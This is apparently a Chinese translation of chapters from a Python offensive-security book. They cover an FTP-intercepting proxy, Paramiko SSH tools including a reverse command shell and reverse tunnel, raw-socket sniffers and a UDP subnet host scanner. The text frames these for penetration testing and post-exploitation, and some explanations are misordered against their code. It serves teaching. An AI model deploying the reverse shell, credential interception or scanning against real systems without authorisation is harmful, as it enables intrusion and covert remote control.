我们在这里使用 `sudo`，因为端口21是一个特权端口，需要管理员或root权限才能监听。现在，使用你最喜欢的FTP客户端，将其设置为使用 `localhost` 和端口21作为其远程主机和端口。当然，你会希望将你的代理指向一个实际会响应你的FTP服务器。当我针对一个测试FTP服务器运行此代理时，我得到了以下结果：

```
[*] Listening on 127.0.0.1:21
[==>] Received incoming connection from 127.0.0.1:59218
0000   32 32 30 20 50 72 6F 46 54 50 44 20 31 2E 33 2E   220 ProFTPD 1.3.
0010   33 61 20 53 65 72 76 65 72 20 28 44 65 62 69 61   3a Server (Debia
0020   6E 29 20 5B 3A 3A 66 66 66 66 3A 32 32 2E 32 32   n) [::ffff:22.22
0030   2E 31 36 38 2E 39 33 5D 0D 0A                     .168.93]..
[<==] Sending 58 bytes to localhost.
[==>] Received 12 bytes from localhost.
0000   55 53 45 52 20 74 65 73 74 79 0D 0A               USER testy..
[==>] Sent to remote.
[<==] Received 33 bytes from remote.
0000   33 33 31 20 50 61 73 73 77 6F 72 64 20 72 65 71   331 Password req
0010   75 69 72 65 64 20 66 6F 72 20 74 65 73 74 79 0D   uired for testy.
0020   0A                                                  .
[<==] Sent to localhost.
[==>] Received 13 bytes from localhost.
0000   50 41 53 53 20 74 65 73 74 65 72 0D 0A             PASS tester..
[==>] Sent to remote.
[*] No more data. Closing connections.
```

你可以清楚地看到，我们能够成功地接收FTP横幅并发送用户名和密码，并且当服务器因凭证不正确而拒绝我们时，它会干净地退出。

### 使用Paramiko的SSH

使用BHNET进行跳转非常方便，但有时加密你的流量以避免检测是明智的。一种常见的方法是使用安全外壳（SSH）隧道流量。但如果你的目标没有SSH客户端（比如99.81943%的Windows系统）怎么办？

虽然Windows上有很棒的SSH客户端，比如Putty，但这是一本关于Python的书。在Python中，你可以使用原始套接字和一些加密魔法来创建你自己的SSH客户端或服务器——但为什么要自己创建，而不是重用呢？Paramiko使用PyCrypto为你提供了对SSH2协议的简单访问。

为了了解这个库是如何工作的，我们将使用Paramiko来建立连接并在SSH系统上运行命令，配置SSH服务器和SSH客户端在Windows机器上运行远程命令，最后弄清楚Paramiko附带的反向隧道演示文件，以复制BHNET的代理选项。让我们开始吧。

首先，使用pip安装程序获取Paramiko（或从 http://www.paramiko.org/ 下载）：

```
pip install paramiko
```

我们稍后会使用一些演示文件，所以请确保你也从Paramiko网站下载它们。

创建一个名为 `bh_sshcmd.py` 的新文件，并输入以下内容：

```python
import threading
import paramiko
import subprocess

def ssh_command(ip, user, passwd, command):
    client = paramiko.SSHClient()
    #client.load_host_keys('/home/justin/.ssh/known_hosts')
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(ip, username=user, password=passwd)
    ssh_session = client.get_transport().open_session()
    if ssh_session.active:
        ssh_session.exec_command(command)
        print ssh_session.recv(1024)
    return

ssh_command('192.168.100.131', 'justin', 'lovesthepython','id')
```

这是一个相当直接的程序。我们创建一个名为 `ssh_command` ❶ 的函数，它连接到SSH服务器并运行单个命令。请注意，Paramiko支持使用密钥 ❷ 进行身份验证，而不是（或除了）密码身份验证。在实际任务中，强烈建议使用SSH密钥身份验证，但为了本示例的易用性，我们将坚持使用传统的用户名和密码身份验证。

### 初步尝试

在演示中，我将在我的 Windows 机器上同时运行服务器和客户端（参见图 2-1）。

![](img/caf3a3e41b8be56370380ed47da722a5_50_0.png)

你可以看到，该进程首先设置我们的 SSH 服务器 ❶，然后从我们的客户端 ❷ 进行连接。客户端成功连接 ❸，我们运行一个命令 ④。我们在 SSH 客户端中看不到任何内容，但我们发送的命令在客户端 ⑤ 上执行，输出被发送到我们的 SSH 服务器 ⑥。

### SSH 隧道

SSH 隧道功能强大，但理解和配置起来可能令人困惑，尤其是在处理反向 SSH 隧道时。

回想一下，我们所有这些工作的目标是在远程 SSH 服务器上运行我们在 SSH 客户端中输入的命令。当使用 SSH 隧道时，输入的命令不会直接发送到服务器，而是将网络流量打包在 SSH 中发送，然后由 SSH 服务器解包并传递。

想象一下你处于以下情况：你可以远程访问内部网络上的 SSH 服务器，但你想访问同一网络上的 Web 服务器。你无法直接访问 Web 服务器，但安装了 SSH 的服务器确实可以访问，而且 SSH 服务器上没有安装你想使用的工具。

解决这个问题的一种方法是设置一个正向 SSH 隧道。无需过多细节，运行命令 `ssh -L 8008:web:80 justin@sshserver` 将以用户 justin 的身份连接到 ssh 服务器，并在你的本地系统上设置端口 8008。任何发送到端口 8008 的内容都将通过现有的 SSH 隧道发送到 SSH 服务器，并传递到 Web 服务器。图 2-2 展示了这一过程。

![](img/caf3a3e41b8be56370380ed47da722a5_51_0.png)

运行命令的简化视图：
`ssh -L 8008:web:80 justin@sshserver`

图 2-2：SSH 正向隧道

这非常酷，但回想一下，没有多少 Windows 系统运行 SSH 服务器服务。不过，我们并非无计可施。我们可以配置一个反向 SSH 隧道连接。在这种情况下，我们以通常的方式从 Windows 客户端连接到我们自己的 SSH 服务器。通过该 SSH 连接，我们还指定 SSH 服务器上的一个远程端口，该端口将被隧道传输到本地主机和端口（如图 2-3 所示）。这个本地主机和端口可以用于，例如，暴露端口 3389 以使用远程桌面访问内部系统，或访问 Windows 客户端可以访问的另一个系统（如我们示例中的 Web 服务器）。

![](img/caf3a3e41b8be56370380ed47da722a5_52_0.png)

运行命令的简化视图：
`ssh -L 8008:web:80 justin@sshserver`

图 2-3：SSH 反向隧道

Paramiko 演示文件中包含一个名为 *rforward.py* 的文件，它正是执行此操作的。它开箱即用，效果完美，因此我不会重新打印该文件，但我会指出几个要点并演示如何使用它。打开 *rforward.py*，跳转到 *main()* 函数，并跟随操作。

```python
def main():
    options, server, remote = parse_options()
    password = None
    if options.readpass:
        password = getpass.getpass('Enter SSH password: ')
    client = paramiko.SSHClient()
    client.load_system_host_keys()
    client.set_missing_host_key_policy(paramiko.WarningPolicy())
    verbose('Connecting to ssh host %s:%d ...' % (server[0], server[1]))
    try:
        client.connect(server[0], server[1], username=options.user,
            key_filename=options.keyfile,
            look_for_keys=options.look_for_keys, password=password)
    except Exception as e:
        print('*** Failed to connect to %s:%d: %r' % (server[0], server[1], e))
        sys.exit(1)

    verbose('Now forwarding remote port %d to %s:%d ...' % (options.port,
        remote[0], remote[1]))

    try:
        reverse_forward_tunnel(options.port, remote[0], remote[1],
            client.get_transport())
    except KeyboardInterrupt:
        print('C-c: Port forwarding stopped.')
        sys.exit(0)
```

因为我们控制着连接的两端，所以我们设置策略以接受我们正在连接的 SSH 服务器的 SSH 密钥 ③ 并建立连接。最后，假设连接已建立，我们运行在调用 ssh_command 函数时传递的命令，在我们的示例中，该命令是 id ④。

让我们通过连接到我们的 Linux 服务器来进行快速测试：

```
C:\tmp> python bh_sshcmd.py
Uid=1000(justin) gid=1001(justin) groups=1001(justin)
```

你会看到它连接后运行了命令。你可以轻松修改此脚本，以便在 SSH 服务器上运行多个命令或在多个 SSH 服务器上运行命令。

那么，在掌握了基础知识之后，让我们修改我们的脚本以支持通过 SSH 在我们的 Windows 客户端上运行命令。当然，通常使用 SSH 时，你会使用 SSH 客户端连接到 SSH 服务器，但由于 Windows 默认不包含 SSH 服务器，我们需要反转这一过程，从我们的 SSH 服务器向 SSH 客户端发送命令。

创建一个名为 *bh_sshRcmd.py* 的新文件，并输入以下内容：²

```python
import threading
import paramiko
import subprocess

def ssh_command(ip, user, passwd, command):
    client = paramiko.SSHClient()
    #client.load_host_keys('/home/justin/.ssh/known_hosts')
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(ip, username=user, password=passwd)
    ssh_session = client.get_transport().open_session()
    if ssh_session.active:
        ssh_session.send(command)
        print ssh_session.recv(1024)#read banner
        while True:
            command = ssh_session.recv(1024) #get the command from the SSH server
            try:
                cmd_output = subprocess.check_output(command, shell=True)
                ssh_session.send(cmd_output)
            except Exception,e:
                ssh_session.send(str(e))
    client.close()
    return

ssh_command('192.168.100.130', 'justin', 'lovsthepython','ClientConnected')
```

> 2. 本讨论扩展了 Hussam Khrais 的工作，相关内容可在 http://resources.infosecinstitute.com/ 找到。

前几行与我们上一个程序类似，新内容从 `while True:` 循环开始。还要注意我们发送的第一个命令是 `ClientConnected`。当我们创建 SSH 连接的另一端时，你就会明白为什么了。

现在创建一个名为 *bh_sshserver.py* 的新文件，并输入以下内容：

```python
import socket
import paramiko
import threading
import sys
# using the key from the Paramiko demo files
host_key = paramiko.RSAKey(filename='test_rsa.key')

class Server (paramiko.ServerInterface):
    def __init__(self):
        self.event = threading.Event()
    def check_channel_request(self, kind, chanid):
        if kind == 'session':
            return paramiko.OPEN_SUCCEEDED
        return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED
    def check_auth_password(self, username, password):
        if (username == 'justin') and (password == 'lovesthepython'):
            return paramiko.AUTH_SUCCESSFUL
        return paramiko.AUTH_FAILED
server = sys.argv[1]
ssh_port = int(sys.argv[2])
try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((server, ssh_port))
    sock.listen(100)
    print '[+] Listening for connection ...'
    client, addr = sock.accept()
except Exception, e:
    print '[-] Listen failed: ' + str(e)
    sys.exit(1)
print '[+] Got a connection!'

try:
    bhSession = paramiko.Transport(client)
    bhSession.add_server_key(host_key)
    server = Server()
    try:
        bhSession.start_server(server=server)
    except paramiko.SSHException, x:
        print '[-] SSH negotiation failed.'
    chan = bhSession.accept(20)
    print '[+] Authenticated!'
    print chan.recv(1024)
    chan.send('Welcome to bh_ssh')
    while True:
        try:
            command= raw_input("Enter command: ").strip('\n')
            if command != 'exit':
                chan.send(command)
                print chan.recv(1024) + '\n'
            else:
                chan.send('exit')
                print 'exiting'
                bhSession.close()
                raise Exception ('exit')
        except KeyboardInterrupt:
            bhSession.close()
except Exception, e:
    print '[-] Caught exception: ' + str(e)
    try:
        bhSession.close()
    except:
        pass
    sys.exit(1)
```

这个程序创建了一个 SSH 服务器，我们的 SSH 客户端（我们想要运行命令的地方）将连接到该服务器。这可以是安装了 Python 和 Paramiko 的 Linux、Windows 甚至 OS X 系统。

在这个例子中，我们使用 Paramiko 演示文件中包含的 SSH 密钥 ❶。我们启动一个套接字监听器 ❸，就像我们在本章前面所做的那样，然后将其 SSH 化 ❷ 并配置认证方法 ❹。当客户端完成认证 ❺ 并向我们发送 `ClientConnected` 消息 ❻ 时，我们在 *bh_sshserver* 中输入的任何命令都会被发送到 *bh_sshclient* 并在 *bh_sshclient* 上执行，输出返回到 *bh_sshserver*。让我们试一试。

顶部的几行代码 ❶ 用于在建立 Parmakio SSH 客户端连接 ❷（这看起来应该非常熟悉）之前，再次检查是否已将所有必要的参数传递给脚本。`main()` 函数的最后一部分调用了 `reverse_forward_tunnel` 函数 ❸。
让我们来看看这个函数。

```python
def reverse_forward_tunnel(server_port, remote_host, remote_port, transport):
    transport.request_port_forward('', server_port)
    while True:
        chan = transport.accept(1000)
        if chan is None:
            continue
        thr = threading.Thread(target=handler, args=(chan, remote_host, remote_port))
        thr.setDaemon(True)
        thr.start()
```

在 Paramiko 中，有两种主要的通信方式：`transport` 负责建立和维护加密连接，而 `channel` 则类似于一个套接字，用于在加密的传输会话上发送和接收数据。这里我们开始使用 Paramiko 的 `request_port_forward` 来转发来自 SSH 服务器上某个端口 ❹ 的 TCP 连接，并启动一个新的传输通道 ❺。然后，通过该通道，我们调用 `handler` 函数 ❻。
但我们还没完成。

```python
def handler(chan, host, port):
    sock = socket.socket()
    try:
        sock.connect((host, port))
    except Exception as e:
        verbose('Forwarding request to %s:%d failed: %r' % (host, port, e))
        return

    verbose('Connected! Tunnel open %r -> %r -> %r' % (chan.origin_addr, chan.getpeername(), (host, port)))

    while True:
        r, w, x = select.select([sock, chan], [], [])
        if sock in r:
            data = sock.recv(1024)
            if len(data) == 0:
                break
            chan.send(data)
        if chan in r:
            data = chan.recv(1024)
            if len(data) == 0:
                break
            sock.send(data)
    chan.close()
    sock.close()
    verbose('Tunnel closed from %r' % (chan.origin_addr,))
```

最后，数据被发送和接收 ⑦。
让我们来试试看。

### 动手实践

我们将从 Windows 系统运行 *rforward.py*，并将其配置为中间人，以便将流量从 Web 服务器通过隧道转发到我们的 Kali SSH 服务器。

```
C:\tmp\demos>rforward.py 192.168.100.133 -p 8080 -r 192.168.100.128:80 --user justin --password
Enter SSH password:
Connecting to ssh host 192.168.100.133:22 ...
C:\Python27\lib\site-packages\paramiko\client.py:517: UserWarning: Unknown ssh-rsa host key for 192.168.100.133: cb28bb4e3ec68e2af4847a427f08aa8b
    (key.get_name(), hostname, hexlify(key.get_fingerprint())))
Now forwarding remote port 8080 to 192.168.100.128:80 ...
```

你可以看到，在 Windows 机器上，我连接到了位于 192.168.100.133 的 SSH 服务器，并在该服务器上打开了 8080 端口，该端口将流量转发到 192.168.100.128 的 80 端口。因此，现在如果我在 Linux 服务器上浏览 http://127.0.0.1:8080，我实际上是通过 SSH 隧道连接到了位于 192.168.100.128 的 Web 服务器，如图 2-4 所示。

![](img/caf3a3e41b8be56370380ed47da722a5_54_0.png)

图 2-4：反向 SSH 隧道示例

如果你切换回 Windows 机器，你也可以在 Paramiko 中看到建立的连接：

```
Connected!  Tunnel open (u'127.0.0.1', 54537) -> ('192.168.100.133', 22) -> ('192.168.100.128', 80)
```

理解和使用 SSH 及 SSH 隧道非常重要。知道何时以及如何使用 SSH 和 SSH 隧道是黑客的一项重要技能，而 Paramiko 使得为现有的 Python 工具添加 SSH 功能成为可能。
在本章中，我们创建了一些非常简单但非常有用的工具。我鼓励你根据需要进行扩展和修改。主要目标是牢固掌握如何使用 Python 网络编程来创建工具，以便在渗透测试、漏洞利用后或漏洞挖掘过程中使用。让我们继续学习使用原始套接字和执行网络嗅探，然后我们将两者结合起来创建一个纯 Python 的主机发现扫描器。

# 3

## 网络：原始套接字与嗅探

网络嗅探器允许你查看进出目标机器的数据包。因此，它们在漏洞利用前后都有许多实际用途。在某些情况下，你可以使用 Wireshark (http://wireshark.org/) 来监控流量，或者使用像 Scapy 这样的 Python 解决方案（我们将在下一章探讨）。然而，知道如何快速编写一个嗅探器来查看和解码网络流量是有优势的。编写这样的工具也会让你深刻体会到那些成熟的工具是多么轻松地就能处理好细节问题，而无需你费太多力气。你可能还会学到一些新的 Python 技术，或许能更好地理解底层网络部分的工作原理。

在上一章中，我们介绍了如何使用 TCP 和 UDP 发送和接收数据，可以说这是你与大多数网络服务交互的方式。但在这些高级协议之下，是网络数据包如何发送和接收的基本构建块。你将使用原始套接字来访问更底层的网络信息，例如原始的 IP 和 ICMP 头。在我们的案例中，我们只对 IP 层及以上感兴趣，因此我们不会解码任何以太网信息。当然，如果你打算执行任何低级攻击，如 ARP 欺骗，或者你正在开发无线评估工具，你需要非常熟悉以太网帧及其用途。

让我们从简要介绍如何发现网络段上的活动主机开始。

### 构建 UDP 主机发现工具

我们嗅探器的主要目标是在目标网络上执行基于 UDP 的主机发现。攻击者希望能够看到网络上的所有潜在目标，以便他们能够集中精力进行侦察和漏洞利用尝试。

我们将利用大多数操作系统在处理关闭的 UDP 端口时的一个已知行为，来确定特定 IP 地址上是否存在活动主机。当你向主机上的一个关闭端口发送 UDP 数据报时，该主机通常会发回一条 ICMP 消息，指示该端口不可达。这条 ICMP 消息表明存在一个活动主机，因为如果我们没有收到对 UDP 数据报的响应，我们会假设没有主机。至关重要的是，我们要选择一个不太可能被使用的 UDP 端口，并且为了最大化覆盖范围，我们可以探测多个端口，以确保我们没有命中一个活动的 UDP 服务。

为什么选择 UDP？向整个子网广播消息并等待 ICMP 响应相应到达，这没有额外开销。这是一个相当简单的扫描器，大部分工作都花在解码和分析各种网络协议头。我们将为 Windows 和 Linux 都实现这个主机扫描器，以最大化在企业环境中使用它的可能性。

我们还可以在扫描器中构建额外的逻辑，对发现的任何主机启动完整的 Nmap 端口扫描，以确定它们是否存在可行的网络攻击面。这些是留给读者的练习，我期待听到你们扩展这个核心概念的创造性方法。让我们开始吧。

### 在 Windows 和 Linux 上进行数据包嗅探

在 Windows 上访问原始套接字与其 Linux 兄弟略有不同，但我们希望拥有将相同的嗅探器部署到多个平台的灵活性。我们将创建套接字对象，然后确定我们运行在哪个平台上。Windows 要求我们通过套接字输入/输出控制（IOCTL）<sup>1</sup> 设置一些额外的标志，以启用网络接口的混杂模式。在我们的第一个示例中，我们只是设置原始套接字嗅探器，读取一个数据包，然后退出。

```python
import socket
import os

# host to listen on
host = "192.168.0.196"

# create a raw socket and bind it to the public interface
if os.name == "nt":
    socket_protocol = socket.IPPROTO_IP
else:
    socket_protocol = socket.IPPROTO_ICMP

sniffer = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket_protocol)

sniffer.bind((host, 0))

# we want the IP headers included in the capture
sniffer.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

# if we're using Windows, we need to send an IOCTL
# to set up promiscuous mode
if os.name == "nt":
    sniffer.ioctl(socket.SIO_RCVALL, socket.RCVALL_ON)

# read in a single packet
print sniffer.recvfrom(65565)

# if we're using Windows, turn off promiscuous mode
if os.name == "nt":
    sniffer.ioctl(socket.SIO_RCVALL, socket.RCVALL_OFF)
```

我们首先使用在网络上嗅探数据包所需的参数来构造套接字对象 ❶。Windows 和 Linux 之间的区别在于，Windows 允许我们嗅探所有传入的数据包，无论协议如何，而 Linux 则强制我们指定我们正在嗅探 ICMP。请注意，我们使用的是混杂模式，这在 Windows 上需要管理员权限，在 Linux 上需要 root 权限。混杂模式允许我们嗅探网卡看到的所有数据包，即使是那些不是发往你特定主机的数据包。接下来，我们设置一个套接字选项 ❷，将 IP 头包含在捕获的数据包中。下一步 ❸ 是确定我们是否使用 Windows，如果是，我们执行额外的步骤，向网卡驱动程序发送一个 IOCTL 以启用混杂模式。如果你在虚拟机中运行 Windows，你可能会收到一个通知，提示客户操作系统正在启用混杂模式；你当然会允许它。现在我们准备好实际执行

> 1. *输入/输出控制（IOCTL）* 是用户空间程序与内核模式组件通信的一种方式。请在此阅读：http://en.wikipedia.org/wiki/Ioctl。

一些嗅探操作，在这种情况下，我们只是打印出整个原始数据包❹，而不进行任何数据包解码。这仅仅是为了测试，确保我们嗅探代码的核心部分能够正常工作。在嗅探到单个数据包后，我们再次检测操作系统是否为Windows，并在退出脚本前禁用混杂模式❺。

### 动手试试

在Windows下打开一个全新的终端或 *cmd.exe* 命令行窗口，然后运行以下命令：

```
python sniffer.py
```

在另一个终端或命令行窗口中，你可以简单地选择一个主机进行ping操作。这里，我们将ping *nostarch.com*：

```
ping nostarch.com
```

在你执行嗅探器的第一个窗口中，你应该会看到一些乱码输出，其内容与下面的示例非常相似：

```
('E\x00\x00:\x0f\x98\x00\x00\x80\x11\xa9\x0e\xc0\xa8\x00\xbb\xc0\xa8\x00\x01\x04\x01\x00\x05\x008\xd6d\n\xde\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x08nostarch\x03com\x00\x00\x01\x00\x01', ('192.168.0.187', 0))
```

你可以看到，我们已经捕获了发往 *nostarch.com* 的初始ICMP ping请求（根据字符串 *nostarch.com* 的出现可以判断）。如果你在Linux上运行此示例，那么你将收到来自 *nostarch.com* 的响应。仅嗅探一个数据包用处不大，因此让我们添加一些功能来处理更多的数据包并解码它们的内容。

### 解码IP层

就其当前形式而言，我们的嗅探器接收到所有的IP头部以及任何更高层的协议，如TCP、UDP或ICMP。这些信息被打包成二进制形式，如上所示，非常难以理解。我们现在将着手解码数据包的IP部分，以便提取有用的信息，例如协议类型（TCP、UDP、ICMP）以及源IP地址和目标IP地址。这将是你日后开始创建进一步协议解析的基础。

如果我们查看网络上实际数据包的样子，你将理解我们需要如何解码传入的数据包。请参考图3-1了解IP头部的构成。

| 比特偏移 | 0–3 | 4–7 | 8–15 | 16–18 | 19–31 |
|---|---|---|---|---|---|
| 0 | 版本 | 头部长度 | 服务类型 | | 总长度 |
| 32 | | 标识 | | 标志 | 片偏移 |
| 64 | 生存时间 | 协议 | | 头部校验和 |
| 96 | | 源IP地址 | | |
| 128 | | 目标IP地址 | | |
| 160 | | 选项 | | |

图3-1：典型的IPv4头部结构

我们将解码整个IP头部（选项字段除外），并提取协议类型、源IP地址和目标IP地址。使用Python的ctypes模块创建一个类似C的结构体，将使我们能够以友好的格式处理IP头部及其成员字段。首先，让我们看看IP头部的C语言定义是什么样子的。

```
struct ip {
    u_char  ip_hl:4;
    u_char  ip_v:4;
    u_char  ip_tos;
    u_short ip_len;
    u_short ip_id;
    u_short ip_off;
    u_char  ip_ttl;
    u_char  ip_p;
    u_short ip_sum;
    u_long  ip_src;
    u_long  ip_dst;
}
```

你现在对如何将C数据类型映射到IP头部值有了概念。在将C代码转换为Python对象时，以C代码作为参考会很有用，因为它使得转换为纯Python变得无缝。值得注意的是，ip_hl和ip_v字段添加了位表示法（:4部分）。这表明它们是位域，宽度为4位。我们将使用纯Python解决方案来确保这些字段正确映射，从而避免进行任何位操作。让我们将IP解码例程实现到sniffer_ip_header_decode.py中，如下所示。

```
import socket

import os
import struct
from ctypes import *
```

```
# 要监听的主机
host = "192.168.0.187"

# 我们的IP头部
class IP(Structure):
    _fields_ = [
        ("ihl",         c_ubyte, 4),
        ("version",     c_ubyte, 4),
        ("tos",         c_ubyte),
        ("len",         c_ushort),
        ("id",          c_ushort),
        ("offset",      c_ushort),
        ("ttl",         c_ubyte),
        ("protocol_num", c_ubyte),
        ("sum",         c_ushort),
        ("src",         c_ulong),
        ("dst",         c_ulong)
    ]

    def __new__(self, socket_buffer=None):
        return self.from_buffer_copy(socket_buffer)

    def __init__(self, socket_buffer=None):

        # 将协议常量映射到其名称
        self.protocol_map = {1:"ICMP", 6:"TCP", 17:"UDP"}

        # 人类可读的IP地址
        self.src_address = socket.inet_ntoa(struct.pack("<L",self.src))
        self.dst_address = socket.inet_ntoa(struct.pack("<L",self.dst))

        # 人类可读的协议
        try:
            self.protocol = self.protocol_map[self.protocol_num]
        except:
            self.protocol = str(self.protocol_num)

# 这应该看起来和前面的例子很熟悉
if os.name == "nt":
    socket_protocol = socket.IPPROTO_IP
else:
    socket_protocol = socket.IPPROTO_ICMP

sniffer = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket_protocol)

sniffer.bind((host, 0))
sniffer.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

if os.name == "nt":
    sniffer.ioctl(socket.SIO_RCVALL, socket.RCVALL_ON)
```

```
try:
    while True:
        # 读取一个数据包
        raw_buffer = sniffer.recvfrom(65565)[0]
        # 从缓冲区的前20个字节创建一个IP头部
        ip_header = IP(raw_buffer[0:20])
        # 打印检测到的协议和主机
        print "Protocol: %s %s -> %s" % (ip_header.protocol, ip_header.src_address, ip_header.dst_address)
# 处理 CTRL-C
except KeyboardInterrupt:
    # 如果我们使用的是Windows，关闭混杂模式
    if os.name == "nt":
        sniffer.ioctl(socket.SIO_RCVALL, socket.RCVALL_OFF)
```

第一步是定义一个Python ctypes结构体❶，它将接收到的缓冲区的前20个字节映射为一个友好的IP头部。如你所见，我们识别的所有字段与前面的C结构体完美匹配。IP类的__new__方法简单地接收一个原始缓冲区（在本例中，是我们从网络上接收到的数据），并从中构建结构体。当__init__方法被调用时，__new__已经完成了对缓冲区的处理。在__init__内部，我们只是进行一些清理工作，为使用的协议和IP地址提供一些人类可读的输出❷。

有了我们新创建的IP结构体，我们现在加入逻辑来持续读取数据包并解析它们的信息。第一步是读取数据包❸，然后将前20个字节❹传递给我们的IP结构体进行初始化。接下来，我们只需打印出我们捕获到的信息❺。让我们试试看。

### 动手试试

让我们测试一下之前的代码，看看我们从发送的原始数据包中提取了什么样的信息。我强烈建议你在Windows机器上进行此测试，因为你将能够看到TCP、UDP和ICMP，这允许你进行一些相当巧妙的测试（例如，打开一个浏览器）。如果你只能使用Linux，那么执行之前的ping测试来看看它的实际效果。

打开一个终端并输入：

```
python sniffer_ip_header_decode.py
```

现在，因为Windows非常“健谈”，你很可能会立即看到输出。我通过打开Internet Explorer并访问www.google.com来测试这个脚本，以下是我们脚本的输出：

```
Protocol: UDP 192.168.0.190 -> 192.168.0.1
Protocol: UDP 192.168.0.1 -> 192.168.0.190
Protocol: UDP 192.168.0.190 -> 192.168.0.187
Protocol: TCP 192.168.0.187 -> 74.125.225.183
Protocol: TCP 192.168.0.187 -> 74.125.225.183
Protocol: TCP 74.125.225.183 -> 192.168.0.187
Protocol: TCP 192.168.0.187 -> 74.125.225.183
```

因为我们没有对这些数据包进行任何深度检查，我们只能猜测这个数据流表示什么。我猜前几个UDP数据包是DNS查询，用于确定google.com的位置，随后的TCP会话是我的机器实际连接并从他们的网络服务器下载内容。

要在Linux上执行相同的测试，我们可以ping google.com，结果将如下所示：

```
Protocol: ICMP 74.125.226.78 -> 192.168.0.190
Protocol: ICMP 74.125.226.78 -> 192.168.0.190
Protocol: ICMP 74.125.226.78 -> 192.168.0.190
```

你已经可以看到局限性：我们只看到了响应，并且仅限于ICMP协议。但因为我们正在构建一个主机发现扫描器，这完全是可接受的。我们现在将应用与解码IP头部相同的技术来解码ICMP消息。

### 解码ICMP

既然我们可以完全解码任何嗅探到的数据包的IP层，我们就必须能够解码我们的扫描器通过向关闭的端口发送UDP数据报而引发的ICMP响应。ICMP消息的内容可能差异很大，但每个消息都包含三个保持一致的元素：类型、代码和校验和字段。类型和代码字段告诉接收主机正在到达的是什么类型的ICMP消息，然后决定了如何正确解码它。

出于我们扫描器的目的，我们寻找的是类型值为3、代码值为3的消息。这对应于ICMP消息中的“目标不可达”类别，代码值为3表示是由“端口不可达”错误引起的。请参考图3-2了解“目标不可达”ICMP消息的示意图。

### 目标不可达消息

| 0–7 | 8–15 | 16–31 |
|---|---|---|
| 类型 = 3 | 代码 | 头部校验和 |
| 未使用 | 下一跳MTU | |
| IP头部及原始数据报数据的前8个字节 | | |

图3-2：目标不可达ICMP消息示意图

如你所见，前8位是类型，接下来的8位包含我们的ICMP代码。一个值得注意的有趣之处是，当主机发送这些ICMP消息之一时，它实际上包含了生成响应的原始消息的IP头部。我们还可以看到，我们将对发送的原始数据报的8个字节进行二次检查，以确保我们的扫描器生成了ICMP响应。为此，我们只需截取接收缓冲区的最后8个字节，以提取我们的扫描器发送的魔术字符串。

让我们在之前的嗅探器中添加更多代码，以包含解码ICMP数据包的能力。将之前的文件保存为*sniffer_with_icmp.py*，并添加以下代码：

```
--snip--
class IP(Structure):
--snip--

class ICMP(Structure):

    _fields_ = [
        ("type",        c_ubyte),
        ("code",        c_ubyte),
        ("checksum",    c_ushort),
        ("unused",      c_ushort),
        ("next_hop_mtu", c_ushort)
    ]

    def __new__(self, socket_buffer):
        return self.from_buffer_copy(socket_buffer)

    def __init__(self, socket_buffer):
        pass

--snip--

    print "Protocol: %s %s -> %s" % (ip_header.protocol, ip_header.src_address, ip_header.dst_address)

    # if it's ICMP, we want it
    if ip_header.protocol == "ICMP":

        # calculate where our ICMP packet starts
        offset = ip_header.ihl * 4

        buf = raw_buffer[offset:offset + sizeof(ICMP)]

        # create our ICMP structure
        icmp_header = ICMP(buf)

        print "ICMP -> Type: %d Code: %d" % (icmp_header.type, icmp_header.code)
```

这段简单的代码在我们现有的IP结构下创建了一个ICMP结构。当主数据包接收循环确定我们收到了一个ICMP数据包时，我们计算原始数据包中ICMP主体的偏移量，然后创建我们的缓冲区并打印出类型和代码字段。长度计算基于IP头部的ihl字段，该字段指示IP头部中包含的32位字（4字节块）的数量。因此，通过将此字段乘以4，我们就知道了IP头部的大小，从而知道下一个网络层（本例中为ICMP）从何处开始。

如果我们用典型的ping测试快速运行此代码，我们的输出现在应该略有不同，如下所示：

```
Protocol: ICMP 74.125.226.78 -> 192.168.0.190
ICMP -> Type: 0 Code: 0
```

这表明ping（ICMP回送）响应已被正确接收和解码。我们现在准备好实现最后一点逻辑，以发送UDP数据报并解释其结果。

现在让我们添加netaddr模块的使用，以便我们可以通过主机发现扫描覆盖整个子网。将你的*sniffer_with_icmp.py*脚本保存为*scanner.py*，并添加以下代码：

```
import threading
import time
from netaddr import IPNetwork,IPAddress
--snip--

# host to listen on
host = "192.168.0.187"

# subnet to target
subnet = "192.168.0.0/24"

# magic string we'll check ICMP responses for
magic_message = "PYTHONRULES!"

# this sprays out the UDP datagrams
def udp_sender(subnet,magic_message):
    time.sleep(5)
    sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    for ip in IPNetwork(subnet):
        try:
            sender.sendto(magic_message,("%s" % ip,65212))
        except:
            pass

--snip--

# start sending packets
t = threading.Thread(target=udp_sender,args=(subnet,magic_message))
t.start()

--snip--
try:
    while True:
        --snip--
        #print "ICMP -> Type: %d Code: %d" % (icmp_header.type, icmp_header.code)

        # now check for the TYPE 3 and CODE
        if icmp_header.code == 3 and icmp_header.type == 3:

            # make sure host is in our target subnet
            if IPAddress(ip_header.src_address) in IPNetwork(subnet):

                # make sure it has our magic message
                if raw_buffer[len(raw_buffer)-len(magic_message):] == magic_message:
                    print "Host Up: %s" % ip_header.src_address
```

这最后一段代码应该相当容易理解。我们定义了一个简单的字符串签名，以便我们可以测试响应是否来自我们最初发送的UDP数据包。我们的udp_sender函数简单地接收我们在脚本顶部指定的子网，遍历该子网中的所有IP地址，并向它们发送UDP数据报。在我们脚本的主体中，就在主数据包解码循环之前，我们在一个单独的线程中启动udp_sender，以确保我们不会干扰嗅探响应的能力。如果我们检测到预期的ICMP消息，我们首先检查确保ICMP响应来自我们的目标子网内。然后我们执行最后的检查，确保ICMP响应包含我们的魔术字符串。如果所有这些检查都通过，我们就打印出ICMP消息来源的源IP地址。让我们试一试。

### 实际测试

